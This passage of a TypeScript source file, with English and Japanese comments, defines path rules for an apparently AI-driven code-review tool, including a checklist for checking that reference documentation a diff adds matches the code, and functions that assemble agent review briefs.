 * enumerated at all, and the reason it is exact-match: `qwen` excludes an
 * agent-context file without touching `qwen-serve-protocol`.
 *
 * 日本語
 * リポジトリのメタ文書やエージェント用コンテキスト文書（QWEN.md, AGENTS.md, CLAUDE.md 等）で、
 * ファイル名（拡張子除く）全体で一致させる。ジャンルと違い、これは慣例的なファイル名の「閉じた」集合
 * ——だからこそ列挙でき、完全一致にできる: `qwen` はエージェント用コンテキストファイルを除外するが、
 * `qwen-serve-protocol` には影響しない。
 */
const NON_CONTRACT_FILE =
  /^(?:contributing|roadmap|code[-_]of[-_]conduct|license|licence|authors|governance|support|qwen|agents|claude)$/i;
/**
 * Trees whose prose the author of a diff does not own. A vendored library or a
 * doc-shaped fixture can carry a whole reference section, and the location
 * branches would govern it — findings against third-party prose are noise the
 * author cannot act on. Another closed, conventional set, for the same reason
 * the meta filenames above are one.
 *
 * 日本語
 * diff の作者が文章を所有していないツリー。ベンダリングされたライブラリや文書形式のテスト用フィクスチャは
 * リファレンス章を丸ごと含むことがあり、場所ベースの分岐がそれを対象にしてしまう——第三者の文章への
 * 指摘は作者が対処できないノイズだ。上のメタファイル名と同じ理由で、これも慣例的な閉じた集合である。
 */
const NOT_OURS =
  /(?:^|\/)(?:vendor|vendors|third[-_]?party|node_modules|fixtures|__fixtures__)\//i;

const CONTRACT_DOCS: PathRule = {
  title: 'Consumer-facing contract documentation',
  // Governance comes from WHERE the document lives, never from a keyword in its
  // name. A keyword branch was tried and withdrawn: `protocol` in a filename
  // fires anywhere in the tree, which put a user guide, a changelog entry and a
  // flat-layout RFC under a checklist whose blockers are graded Critical, and no
  // amount of adding exclusions closed it — each audit round found another form,
  // which is the signal that the entrance space does not enumerate. It also
  // backtracked quadratically: `[^/]*(keyword)[^/]*\.mdx?$` paid a failing tail
  // scan once per keyword occurrence, 403 ms on a 96 kB path that git accepts,
  // synchronously inside every agent-brief build — the shape the JAVA checklist
  // in this same file grades a denial-of-service hole.
  //
  // The cost of location-only is real and deliberate: a repository that keeps
  // its wire reference outside a documentation or SDK tree (`PROTOCOL.md` at the
  // root, `spec/wire.md`) is not governed. That is the precision side of the
  // trade this file already takes everywhere else, and a project that wants the
  // checklist anyway has `.qwen/review-rules.md`.
  //
  // The reverse cost — non-contract prose inside a governed section — is
  // answered only where it can be answered by a closed set (the genres above,
  // the meta filenames above). Beyond that it is accepted rather than
  // enumerated: measured on this repository, 44 of the 55 tracked documents
  // under `docs/developers/` are integrator references (the daemon and tool
  // references, the SDK guides, the wire protocol), and deciding document KIND
  // inside a reference tree is the same non-converging shape that took the
  // keyword branch out. An agent handed a contributing guide finds nothing —
  // the checklist is diff-scoped and its exclusions are explicit — so the
  // residue is tokens, not false findings.
  //
  // 日本語
  // 対象かどうかは文書が「どこにあるか」で決め、名前のキーワードでは決めない。キーワード分岐は一度
  // 試して撤回した: ファイル名の `protocol` はツリーのどこでも発火し、ユーザーガイド・changelog の
  // 項目・フラット配置の RFC までブロッカーが Critical 扱いのチェックリストの対象にしてしまった。
  // 除外をいくら足しても塞がらず、監査のたびに別の形が見つかった——入口の空間が列挙しきれない
  // という兆候だ。しかも二乗時間のバックトラックもあった: `[^/]*(keyword)[^/]*\.mdx?$` は
  // キーワード出現ごとに失敗する末尾走査を払い、git が受け付ける 96 kB のパスで 403 ms かかった。
  // それがエージェントのブリーフ構築のたびに同期的に走る——同じファイル内の JAVA チェックリストが
  // サービス拒否（DoS）の穴と評価する形そのものだ。
  //
  // 場所のみで判定するコストは現実のもので、意図的に受け入れている: ワイヤ仕様のリファレンスを
  // ドキュメントや SDK のツリーの外に置くリポジトリ（ルートの `PROTOCOL.md`、`spec/wire.md`）は
  // 対象にならない。これはこのファイルが他のすべての箇所で取っている「精度（precision）」側の
  // トレードオフであり、それでもチェックリストが欲しいプロジェクトには `.qwen/review-rules.md` がある。
  //
  // 逆方向のコスト——対象セクション内にある契約でない文章——には、閉じた集合で答えられる場合
  // （上のジャンルとメタファイル名）だけ答える。それ以上は列挙せず受け入れる: このリポジトリで
  // 測ったところ、`docs/developers/` 配下で追跡されている 55 文書のうち 44 は統合者（integrator）
  // 向けリファレンス（デーモンやツールのリファレンス、SDK ガイド、ワイヤプロトコル）であり、
  // リファレンスツリーの中で文書の「種類」を判定するのは、キーワード分岐を撤回させたのと同じ
  // 収束しない形だ。コントリビューションガイドを渡されたエージェントは何も見つけない——
  // チェックリストは diff 範囲限定で除外も明示的——ので、残るのはトークンの浪費であって誤検知ではない。
  //
  // 【補足】判定手順:
  //   1. Markdown 系拡張子（.md/.mdx/.markdown/.mdown）でなければ対象外
  //   2. vendor / node_modules / fixtures など他者のツリー（NOT_OURS）なら対象外
  //   3. designs/ plans/ rfcs/ 等のディレクトリ配下（NON_CONTRACT_DIR）なら対象外
  //   4. 拡張子を除いたファイル名がメタ文書名（NON_CONTRACT_FILE）かジャンル名トークンを含む
  //      （NON_CONTRACT_STEM）なら対象外
  //   5. 残ったもののうち docs/{developer(s),api(s),reference(s),protocol(s)}/ 配下、
  //      またはリポジトリ直下・packages/ 直下・lib(s)/ 直下の sdk* ディレクトリ配下なら対象
  matches: (p) => {
    if (!/\.(?:mdx?|markdown|mdown)$/i.test(p)) return false;
    if (NOT_OURS.test(p)) return false;
    if (NON_CONTRACT_DIR.test(p)) return false;
    // Extension-stripped: `NON_CONTRACT_FILE` matches a whole stem, so the
    // strip is what decides `docs/api/CONTRIBUTING.md`.
    // 日本語
    // 拡張子を取り除く: `NON_CONTRACT_FILE` は語幹（stem）全体と一致させるので、この除去によって
    // `docs/api/CONTRIBUTING.md` が対象外と判定される。
    const stem = p.slice(p.lastIndexOf('/') + 1).replace(/\.[a-z]+$/i, '');
    if (NON_CONTRACT_FILE.test(stem)) return false;
    if (NON_CONTRACT_STEM.test(stem)) return false;
    return (
      // Any depth on purpose: a package-local reference section
      // (`packages/foo/docs/api/`) is an ordinary monorepo shape. What that
      // admits and should not — a vendored or fixture tree carrying its own
      // docs section — is answered by `NOT_OURS` above rather than by anchoring
      // this branch, which would drop the package-local case with it.
      // 日本語
      // 意図的に任意の深さで一致させる: パッケージ内のリファレンス章（`packages/foo/docs/api/`）は
      // モノレポではよくある形だ。それで入ってしまう不要なもの——独自の docs 章を持つベンダリング
      // ツリーやフィクスチャツリー——は、この分岐をアンカー固定するのではなく上の `NOT_OURS` で
      // 弾く（アンカー固定するとパッケージ内のケースまで落ちてしまう）。
      /(?:^|\/)docs\/(?:developers?|apis?|references?|protocols?)\//i.test(p) ||
      // Anchored to a package root: an `sdk*` segment at any depth also matched
      // `docs/users/sdk/quickstart.md` and `examples/sdk/README.md`, which is
      // the tree-wide entrance the keyword branch was withdrawn for.
      // 日本語
      // パッケージのルートにアンカー固定する: 任意の深さの `sdk*` セグメントだと
      // `docs/users/sdk/quickstart.md` や `examples/sdk/README.md` にも一致してしまい、
      // それはキーワード分岐を撤回する原因となったツリー全体への入口と同じだ。
      /^(?:packages\/|libs?\/)?sdks?(?:-[a-z0-9]+)*\//i.test(p)
    );
  },
  checklist: `The reader of this document cannot read your code. It is a wire protocol, an API reference or an SDK guide — someone writes a client against it, ships that client, and never sees the implementation that was supposed to back the sentence they built on. Every other lens in this review reads the code and asks whether it is right. This one reads the **prose the diff added** and asks whether the code makes it true.

That prose is also the only place in the PR where the contract appears in falsifiable form. Code comments state intent and tests state examples; a reference document states the general rule — "advances exactly once", "is written before the event is published", "is absent until the first such terminal", "is never earlier than the creation time". Each of those has a truth value, the author already wrote it, and nothing else in this review is looking at it. In a live verification of one protocol-doc change, a single changed hunk carried **twelve** independently falsifiable assertions.

**You are reviewing this diff, not auditing this file.** A reference document is long and some of it has been wrong for years. In scope: prose this diff **adds or changes**, and prose this diff **leaves standing that its own code change falsifies**. Out of scope: everything else on the page.

**Method — split, then rule.** A paragraph is not one claim. Break the changed prose into the smallest statements that can independently be true or false and rule on each separately; a paragraph judged as a unit gets the verdict of its most plausible sentence. Resolve each statement the way this review resolves any failure scenario: trace it to the code path that implements it, or — when it is runnable and reading has not settled it — **run it**. Never resolve a doc claim by re-reading the doc, and never by quoting the same sentence back as its own evidence.

**A negative claim needs a positive control.** Reference prose is full of negatives — "X never advances it", "this does not invalidate the cache", "the field is absent before the first Y". A negative is only as good as an instrument that would have seen the positive, so before reporting that a documented "never" holds, show the same probe observing the case where it **does** happen. Without that, "the documented invariant holds" and "my probe never looked" are the same observation.

**Blockers (Critical):**

- **A statement the code cannot satisfy.** The document says a field is always present and a live path returns without setting it; it says a value is monotonic and a path assigns it from a source that can go backwards; it says a request is idempotent and the second call is not. An integrator builds on that sentence and their client is wrong in a way neither their tests nor yours will show, because both sides believe the document. Report the statement verbatim, the code path that falsifies it, and the observation that settles it.
- **Prose this change silently falsified.** The diff changes an externally-observable behaviour — a status code, a field's presence or type, an ordering, an error shape, a default — and the paragraph describing the old behaviour is still on the page, unchanged, now wrong. This is the failure a diff-scoped read misses by construction: the wrong lines are the ones the diff did **not** touch. Take each externally-observable behaviour the diff changes and grep the reference docs for the sentence that describes it.
- **A guarantee wider than the code's.** The document generalizes ("always", "never", "any", "every") where the implementation covers one case, or promises a property — ordering, exactly-once, durability, atomicity — the code provides only on the happy path. Name the input or the state that leaves the guarantee.

**Recommendations (Suggestion):**

- **A documented behaviour nothing tests.** The statement is true today and no test pins it, so the next refactor is free to break the contract without turning anything red. Name the statement and the test that should exist — one Suggestion for the set, never one per sentence.
- **A contract carried only in prose that the type or schema could carry.** An optional field the document says is "absent before X" while the published type says merely optional; an enumerated set of values the document lists and the schema leaves as a bare string. The document is doing work the machine-readable artifact could do, and only one of the two is checked by anybody's build.

**Not a finding, ever:**

- Wording, tone, grammar, heading level, ordering, or formatting of the prose. This is not a copy edit, and a review that opens with a comma is a review the author stops reading.
- A document that is merely **silent** about something the diff adds. Silence is the sibling-parity question and another lens already owns it; this rule is about statements that are **wrong**, not statements that are missing.
- Aspirational or roadmap text the document itself marks as such ("planned", "not yet implemented", "experimental"), and any prose describing a deliberately unimplemented surface.
- Imprecision no reasonable integrator could act on wrongly. "Fast", "small", "recent" are not falsifiable and are not defects.
- A claim about behaviour outside this repository — another service's response, a platform's guarantee — unless the diff itself is what asserts it.

**Favour precision over recall here.** A documentation finding is the cheapest kind for an author to dismiss, and the second dismissal teaches them to skim the rest of the review. Every finding names the exact sentence, the exact code path or observation that contradicts it, and what the sentence should say instead — a finding that reports a mismatch without saying which side is wrong is not actionable, and on this rule the answer is often that the **code** is right and the sentence is what has to change.`,
};

/** Every rule, in the order their checklists are appended. （全ルール。チェックリストが追記される順序で並ぶ。） */
export const PATH_RULES: PathRule[] = [
  GITHUB_ACTIONS,
  SHELL_LANES,
  JAVA,
  CONTRACT_DOCS,
];

// 【補足】JAVA ルールの outOfScope。テストソース（src/test 等）、package-info / module-info、
// ビルド生成ソース（target/ や build/ 配下の generated*）を「ホットパスにならないもの」と判定する。
// 判定結果は describePaths() での並び順（後ろへ回す）にのみ使われ、ルールの適用自体は外さない。
function isOutOfScope(p: string): boolean {
  return (
    /src\/(test|integrationTest|integTest|androidTest|testFixtures)\//i.test(
      p,
    ) ||
    /(?:^|\/)(?:package-info|module-info)\.java$/i.test(p) ||
    /(?:^|\/)(?:target|build)\/(?:generated-sources|generated-test-sources|generated)\//i.test(
      p,
    )
  );
}

/**
 * The triggering paths named in a rule's heading — capped. A workflow rule
 * matches one or two files; a Java rule matches every source file in a large
 * PR, and listing hundreds of paths in the heading of every agent's brief is
 * ~11 KB of a list the agent already has from its file table. Name the first
 * few and a count; the checklist, not the path list, is what the heading is
 * for.
 *
 * 日本語
 * ルールの見出しに載せる、発火のきっかけになったパス——上限付き。ワークフロールールは 1〜2 ファイルに
 * しか一致しないが、Java ルールは大きな PR ではすべてのソースファイルに一致し、全エージェントの
 * ブリーフの見出しに数百のパスを並べると、エージェントがファイル表で既に持っているリストに
 * 約 11 KB を費やすことになる。最初の数件と残り件数だけを示す——見出しの目的はチェックリストで
 * あってパス一覧ではない。
 *
 * 【補足】例: 12 件一致した場合の出力は `a, b, …（10 件）, …and 2 more`。
 * `readonly string[]` は呼び出し側の配列を変更しないことを型で保証する（Java の不変ビューに近い）。
 */
function describePaths(rule: PathRule, which: readonly string[]): string {
  const CAP = 10;
  // Paths a rule's own checklist scopes out (the JAVA rule's test, generated,
  // and info-only sources) go after the paths the checklist is written for, so
  // a PR that is mostly such files must not fill the capped heading with them.
  // A rule without such a scoping keeps diff order — the lane rule's test
  // scripts are its primary subject, not noise to demote.
  // 日本語
  // ルール自身のチェックリストが対象外とするパス（JAVA ルールのテスト・生成・info のみのソース）は、
  // チェックリストの本来の対象パスの後ろに回す。そうしないと、そうしたファイルが大半を占める PR で
  // 上限付きの見出しがそれらで埋まってしまう。そうしたスコープ指定を持たないルールは diff 順のまま
  // ——レーンルールにとってテストスクリプトは主対象であり、後ろに回すべきノイズではない。
  // 【補足】`rule.outOfScope ?? (() => false)` は「未定義なら常に false を返す関数を使う」の意。
  // `??`（Null 合体演算子）は左辺が null/undefined のときだけ右辺を採用する。
  const demoted = rule.outOfScope ?? (() => false);
  const prod = which.filter((p) => !demoted(p));
  const rest = which.filter((p) => demoted(p));
  const ordered = [...prod, ...rest];
  if (ordered.length <= CAP) {
    return ordered.join(', ');
  }
  return `${ordered.slice(0, CAP).join(', ')}, …and ${ordered.length - CAP} more`;
}

/**
 * The checklists that govern `paths`, as a brief section — or `''` when none do.
 *
 * Scoped to what the agent can actually see. An agent whose territory holds no
 * workflow is not handed the workflow checklist: a rule that fires on every review
 * is a rule that gets skimmed, and this one has to be read.
 *
 * 日本語
 * `paths` に適用されるチェックリストを、ブリーフの 1 セクションとして返す——どれも該当しなければ `''`。
 *
 * エージェントが実際に見られる範囲に限定する。テリトリーにワークフローを含まないエージェントには
 * ワークフローのチェックリストを渡さない: 毎回のレビューで発火するルールは読み飛ばされるが、
 * このルールは読まれなければならない。
 *
 * 【補足】処理の流れ:
 *   1. PATH_RULES のうち、paths のどれか 1 つにでも一致するルールを抽出（順序は PATH_RULES のまま）
 *   2. 見出し `## Rules for the files in front of you` を置く
 *   3. ルールごとに `### <title> — <一致パス（上限付き）>` とチェックリスト本文を追加
 *   4. 改行で連結し末尾の空白を除いて返す
 * 呼び出し元: agent-prompt.ts の buildChunkAgentPrompt() と buildRoleBrief()。戻り値が空でなければ
 * プロンプトの parts に追加される。
 */
export function pathRulesFor(paths: readonly string[]): string {
  const hit = PATH_RULES.filter((r) => paths.some((p) => r.matches(p)));
  if (hit.length === 0) return '';
  const parts = ['## Rules for the files in front of you', ''];
  for (const r of hit) {
    const which = paths.filter((p) => r.matches(p));
    parts.push(
      `### ${r.title} — ${describePaths(r, which)}`,
      '',
      r.checklist,
      '',
    );
  }
  return parts.join('\n').trimEnd();
}
